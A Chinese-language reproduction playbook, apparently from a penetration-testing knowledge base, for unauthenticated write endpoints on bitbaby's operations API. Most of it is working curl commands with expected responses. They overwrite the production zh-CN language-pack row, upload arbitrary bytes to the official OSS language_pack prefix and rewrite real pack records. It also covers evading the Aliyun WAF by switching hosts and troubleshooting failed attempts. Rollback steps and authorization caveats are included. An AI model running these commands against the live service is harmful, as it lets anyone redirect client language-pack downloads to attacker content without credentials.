# bitbaby /operations/api/app/language/save 零鉴权 UPSERT（篡改全客户端语言包分发源）

## 一句话
`POST /operations/api/app/language/save` 无任何鉴权，可对 `app_language_file` 表按 `language` 做 UPSERT；
同一管理面的 `POST /operations/api/app/language/download` 会把这些行当作语言包下载清单回吐，
而官方安卓客户端反编译后确认调用的就是这个 download 接口 → 分发源可被匿名改写。
配套的 `POST /operations/api/common/upload_language_pack` 同样零鉴权，可把任意字节写进官方 OSS
`bitbaby-public/language_pack/` 并改写 `get_language_pack` 的真实 `type=1/2` 记录。
两条链组合起来，实测可把**真实生产语言包分发目标**替换为我方对象（随后可回滚）。

## 前置条件
- 目标 443 可达；**零 Cookie / 零 token / 零签名**。
- 用 `web-api.bitbaby.com`：同一路径在 `api.bitbaby.com` 上 `save` 会被阿里云 WAF 405 拦（2657B 拦截页）。
- `curl --noproxy '*'` 直连（该族主机经平台 mitm 代理会 TLS EOF 或拿到假回包）。
- `Content-Type: application/json`（save/download/get_language_pack）；upload 用 multipart。
- 只用**自建唯一 language 名**（如 `zzq<随机数字>`）做常规验证：写入是覆盖语义，且未发现删除接口。
- 若确需证明可覆盖真实语言名（finding 280 做过），**必须先快照原行**（version/fileUrl/hashCode），
  测完立刻用原值 UPSERT 回滚，并 download 回读确认恢复；不得向真实客户端推送。

## Step 0 · 取 OpenAPI 规范（确认路径与请求模型，排除路径猜测）
```bash
curl -sk --noproxy '*' 'https://api.bitbaby.com/operations/api/v3/api-docs' -o apidocs.json
# 期望 200 / ~39730B / springdoc OpenAPI 3.1 / paths 约 94
grep -o '/app/language/[a-z]*' apidocs.json | sort -u
# → /app/language/save, /app/language/download
```
请求模型（文档原文结构）：
- `save`：`AppLanguageFileReq{ languageFileList:[{version, push, fileUrl, language, hashCode}] }`
- `download`：`AppLanguageFileParam{ languageList }`

## Step 1 · 读基线（匿名可全量读取，同时抄快照）
```bash
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/app/language/download' \
  -H 'Content-Type: application/json' -d '{}'
```
期望：`200`，`data` 为 514–521 行左右，每行 `{version,fileUrl,language,hashCode}`。
（记下行数，作为后面 +1 的对照。）

实测真实行快照：
```json
{"version":"0","fileUrl":"https://file.bitbaby.com/operate-web/backstage/exchange_pc_zh_CN.json","language":"zh-CN","hashCode":"0"}
```

## Step 2 · 零凭证写入（主证）
```bash
MARK=zzq<随机数字>
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/app/language/save' \
  -H 'Content-Type: application/json' \
  -d "{\"languageFileList\":[{\"version\":\"99999\",\"fileUrl\":\"https://example.invalid/$MARK\",\"language\":\"$MARK\",\"hashCode\":\"h_$MARK\",\"push\":\"1\"}]}"
```
期望：
```json
{"code":"0","msg":"Succeed","data":1,"succ":true}
```
`data=1` 即影响 1 行。

## Step 3 · 回读证明持久化
```bash
# 3a 全量：行数应 +1
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/app/language/download' \
  -H 'Content-Type: application/json' -d '{}'

# 3b 按 language 过滤：只应返回自建这一行
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/app/language/download' \
  -H 'Content-Type: application/json' \
  -d "{\"languageList\":[\"$MARK\"]}"
```
判据：响应里出现 `language=$MARK` 且 `fileUrl=https://example.invalid/$MARK`、`version=99999`。

## Step 4 · 证明是 UPSERT / 覆盖语义（不是 append-only）
```bash
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/app/language/save' \
  -H 'Content-Type: application/json' \
  -d "{\"languageFileList\":[{\"version\":\"100000\",\"fileUrl\":\"https://example.invalid/UPDATED_$MARK\",\"language\":\"$MARK\",\"hashCode\":\"h2_$MARK\",\"push\":\"1\"}]}"
# 再按 languageList 过滤
```
期望：save 仍 `code=0 data=1`；过滤结果**仍只有 1 行**，且 `version=100000`、`fileUrl` 已被替换。
→ 同一 `language` 再次写入会覆盖既有行；对真实语言名照做即可把该语言的下载地址指向验证者主机。

## 生产影响实证（finding 280）：真实 locale 行 + 真实 type1/2 记录被替换（已回滚）

### P1 · 快照真实行
`download {}` → `200 / 68859B / 521 行`，其中：
```json
{"version":"0","fileUrl":"https://file.bitbaby.com/operate-web/backstage/exchange_pc_zh_CN.json","language":"zh-CN","hashCode":"0"}
```

### P2 · 零凭证 UPSERT 真实 zh-CN 行
```bash
curl -sk --noproxy '*' -X POST 'https://web-api.bitbaby.com/operations/api/app/language/save' \
  -H 'Content-Type: application/json' \
  -d '{"languageFileList":[{"language":"zh-CN","version":"0","fileUrl":"https://file.bitbaby.com/language_pack/1795046900001.zip","hashCode":"0","push":"1"}]}'
# → 200 {"code":"0","msg":"Succeed","data":1,"succ":true}
```
回读：
```bash
curl -sk --noproxy '*' -X POST 'https://web-api.bitbaby.com/operations/api/app/language/download' \
  -H 'Content-Type: application/json' -d '{"languageList":["zh-CN"]}'
# → {"code":"0","data":[{"version":"0","fileUrl":"https://file.bitbaby.com/language_pack/1795046900001.zip","language":"zh-CN","hashCode":"0"}]}
```
判据：原官方地址 `.../operate-web/backstage/exchange_pc_zh_CN.json` 已被替换。

### P3 · 零凭证上传任意字节到官方 OSS 语言包前缀
```bash
printf 'ARTX-MARK-<随机>' > 1795046900001.zip    # 纯文本也行
curl -sk --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/operations/api/common/upload_language_pack' \
  -F 'file=@1795046900001.zip;type=application/zip' -F 'type=1'
# → {"code":"0","msg":"Succeed","data":{"fileAddress":"https://bitbaby-public.oss-ap-northeast-1.aliyuncs.com/language_pack/1795046900001.zip","message":"语言包上传成功"},"succ":true}
```

### P4 · 真实 type 记录被改写 + 官方域回读
```bash
curl -sk --noproxy '*' -X POST 'https://web-api.bitbaby.com/operations/api/common/get_language_pack' \
  -H 'Content-Type: application/json' -d '{"type":1}'
# → fileName=1795046900001.zip / dataVersion=1795046900001 / ctime=1795012155000
# type=2 同样生效
curl -s --noproxy '*' -D - 'https://file.bitbaby.com/language_pack/1795046900001.zip'
# → HTTP 200 / 33B / Content-Type: application/zip / 正文=我方 marker
```

### P5 · 回滚（改真实数据后必做）
```bash
# 恢复真实语言行（用 P1 快照原值）
curl -sk --noproxy '*' -X POST 'https://web-api.bitbaby.com/operations/api/app/language/save' \
  -H 'Content-Type: application/json' \
  -d '{"languageFileList":[{"language":"zh-CN","version":"0","fileUrl":"https://file.bitbaby.com/operate-web/backstage/exchange_pc_zh_CN.json","hashCode":"0","push":"1"}]}'
# 再 download languageList=["zh-CN"] 回读确认原值恢复
```
type1/2 记录用原字节重传恢复；注意**原文件名重传会返回 `10001`**，只能改用新的「纯数字.zip」名恢复记录，
因此 OSS 上会残留 marker 对象（无删除接口）——在报告里标注残留即可。

## 影响链（已验证到哪一层）
1. 规范暴露：`/operations/api/v3/api-docs` 匿名可读，给出写接口精确路径与字段。
2. 读：`download` 匿名全量读 514–521 行语言包清单。
3. 写：`save` 匿名 UPSERT，`data=1`，回读可见；可写自建 language，也可覆盖真实 `zh-CN` 行。
4. 覆盖：同 language 二次写入替换原 fileUrl；真实行已实测被替换。
5. 上传写面：`upload_language_pack` 匿名写 OSS + 改写 `get_language_pack` 的真实 type=1/2 记录。
6. 官方域回读：`file.bitbaby.com/language_pack/<name>.zip` 匿名 200，内容为提交字节。
7. 客户端消费：官方 APK 的 `lib/arm64-v8a/libapp.so` 字符串表含
   `"/operations/api/app/language/download"`、`"languageList"`、`"fileUrl"`，
   且客户端直接消费绝对 fileUrl → 内容注入前提成立
   （本条已证到"分发源/记录被替换"，不要再向上编造客户端实际执行代码的证据）。

## 阴性 / 失败原因表
| 现象 | 原因 |
|---|---|
| HTTP 405 + 2657B 阿里云拦截页 | 打到了 `api.bitbaby.com` 的 `/app/language/save`，"save" 关键词被 WAF 拦；换 `web-api.bitbaby.com` |
| `code=10001` 118B | 动作名写错，或打到 nginx/SPA 兜底路由；upload 时为扩展名非 `.zip`、文件名含路径穿越、部件名不是 `file`，以及用已被占用的原文件名重传 |
| `code=10002` Not logged-in | 打到了 `upload_img` / `upload_qrcode`（这两个确实要登录） |
| `code=10020` | upload 缺 `type` 字段 |
| HTML / SPA / 空回包 | 本机或平台代理改写，加 `--noproxy '*'` 直连 |
| save `data=0` | 请求体结构不符（如漏 `languageFileList` 外层、字段名拼错、`language` 为空） |
| upload `code=0` 但 `get_language_pack type=0` 记录不变 | `type=0` 疑似受保护，上传只落 OSS 不改记录；改用 type=1/2 才是记录改写的有效面 |

## 与同族条目的关系
- `bitbaby-operations-upload-language-pack-unauth-arbitrary-upl`（KB id 23398）是**上传型**写面：
  `/operations/api/common/upload_language_pack` 写 OSS `language_pack/` 并改 `get_language_pack` 记录。
- 本条是**表写入型**写面：直接 UPSERT `app_language_file`，走 `/app/language/download` 分发；
  并给出两者组合后的生产面实证与回滚步骤。
- 两条独立入口、同一根因（operations 管理面缺少鉴权）。

## 清理/边界
- `save` 无公开 delete 接口；常规验证只能用一次性唯一 language 名，并在报告中标注残留行。
- 覆盖真实语言行属破坏性操作：只在获得授权后做，先快照、后回滚、再回读确认。
- 不要向真实客户端推送改动；不要改非目标行。